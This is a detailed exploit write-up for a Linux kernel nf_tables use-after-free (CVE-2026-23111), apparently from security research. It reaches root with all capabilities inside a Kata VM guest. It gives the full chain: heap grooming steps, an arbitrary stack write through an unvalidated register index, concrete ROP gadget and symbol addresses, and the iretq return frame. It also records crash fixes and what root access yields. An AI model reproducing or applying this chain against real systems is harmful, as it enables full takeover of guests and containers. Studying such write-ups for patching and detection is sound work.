# CVE-2026-23111 → LPE on 6.6.95.bck.4-rc6 (Kata guest)

**Result: `uid=0` in the *init* user namespace, `CapEff=0x1ffffffffff` (all 41 caps),
debugfs mountable, kprobe registerable, `/proc/kallsyms` shows real addresses.
3/3 successful runs, no panic, no crash of the host or the guest.**

## 1. Primitive: the catchall UAF is a *write*, not just a read

`nft_set_catchall_destroy()` (`net/netfilter/nf_tables_api.c`) frees every catchall
element while the set's `catchall_list` still holds it → dangling `struct nft_set_elem`
in `set->catchall_list`.

Recovery of that slot with an **`nft_table` userdata** buffer gives a *fully
attacker-controlled 120-byte object* whose address we can obtain:

| step | object | why |
|---|---|---|
| 1 | `msg_msg` (80B text) | leak the slot address via `MSG_COPY` → gives `U` |
| 2 | `msgrcv` | free the slot again (LIFO) |
| 3 | 64 × `nft_table` udata (120B) | reclaim the same slot, all identical |
| 4 | `NFT_MSG_GETRULE` name read-back | confirms reclaim; `U` now holds our bytes |

The stale element is later interpreted as `struct nft_chain` (120 B) through
`nft_rule_for_each_expr` on `chain->blob_gen_*`; pointing both blob slots at `U`
makes the kernel walk *our* fake blob.

## 2. From UAF to arbitrary write

`nft_immediate_eval` does **not validate `dreg`**:

```
movzx edx,[rdi+0x18]   ; dreg  0..255  (no check!)
movzx ecx,[rdi+0x19]   ; dlen  1..16
lea   rax,[rsi+rdx*4]  ; &regs + dreg*4
memcpy(rax,[rdi+8],rcx)
```

so one expression = a 16-byte write at `regs + dreg*4`, i.e. offsets `0..1020`
behind the register file of `nft_do_chain` — **that is the stack**.

Frame arithmetic (no stack address needed, so `VMAP_STACK` is a non-issue):
`sub rsp,0x100`, `regs = rsp+0x28`, return address at `rsp+0x130` → **`dreg = 66`**.
Six fake `nft_immediate`s with `dreg = 66,70,74,78,82,86` write 12 qwords that
overwrite the return address and the caller's frame above it.

> Note: the public write-up's `leave; ret` / `rbp` pivot **does not apply here** —
> at `call rax` in `nft_do_chain` `rbp` holds the *static* `nft_immediate_ops`
> pointer (`cmp rax,rbp` fast path), so `leave` would set `rsp` into `.rodata`.

## 3. ROP → `commit_creds(init_cred)` → KPTI trampoline → `win()`

```
pop rdi ; ret       0xffffffff810038b4   (verified 5f c3 at runtime)
init_cred           0xffffffff82ba8520
commit_creds        0xffffffff8110ce80
swapgs_restore_regs_and_return_to_usermode+0x20  0xffffffff81e010b0
frame: +0x10 RIP=win +0x18 CS=0x33 +0x20 RFLAGS=0x202 +0x28 RSP +0x30 SS=0x2b
```

Why it is this easy on this kernel:

* **KASLR slide = 0** — `0xffffffff81aa0bd0` disassembles byte-identical to the
  static image; `mitigations=off` in `/proc/cmdline`.
* **KPTI is patched out at runtime** (`mitigations=off`), so the trampoline at
  `0xffffffff81e01110` is just `pop rax; pop rdi; swapgs; iretq` (no CR3 switch).
* `panic_on_oops=0`, `CONFIG_X86_KERNEL_IBT` unset → plain `ret` hijack works.
* `CONFIG_PREEMPT_NONE=y` → `rcu_read_lock` is a barrier, no preempt count to fix.
* stack canary is at `regs+0xd0`; writes start at `regs+0x108` → untouched.

## 4. Two crashes worth recording

1. `strlen` oops (`RDI=0x8000...0001`) — the *read* primitive's `strlen` walks off a
   bogus pointer; fixed by validating every dereference (`kaddr_ok`).
2. `traps: general protection fault ip:48291d ... in lpe` after the exploit "worked".
   `0x48291d` is `movaps %xmm1,0x10(%rsp)` inside glibc: `win()` was entered with
   `rsp%16==0`, while the SysV ABI requires `==8` at function entry. One `- 8` on the
   landing stack fixed it — **the ROP chain itself was already correct**.

Also: `poc/markers.h` offsets are relative to `_text-0xE00000`;
`initcall_blacklist` actually sits at `0xffffffff82000000`.

## 5. What root buys (measured)

```
uid=0 euid=0
CapEff/CapBnd: 000001ffffffffff        # all caps in init_user_ns
mount -t debugfs none /sys/kernel/debug   -> OK
echo 'p:myprobe nft_do_chain' > .../kprobe_events  -> OK
head /proc/kallsyms -> ffffffff81000000 T _stext
```

So: full `/proc/kallsyms`, ftrace/kprobes, debugfs, module loading (none, `MODULES=n`),
`/dev/mem`-class access, and the ability to read every other process's memory —
compromising the *entire guest*, not just the container.

## 6. Residual weaknesses of this chain

* Needs `unshare(CLONE_NEWUSER|CLONE_NEWNET)` (available here) and nf_tables.
* Heap grooming is deterministic on this build (3/3 runs), but it is still
  grooming: any udata allocation in between can steal the slot, and a miss ends
  with the task killed by an oops (`panic_on_oops=0`, so the VM survives).
* One-way: no cleanup of the freed catchall, so each run leaves a dangling
  element (harmless, but detectable by a checker that walks `catchall_list`).
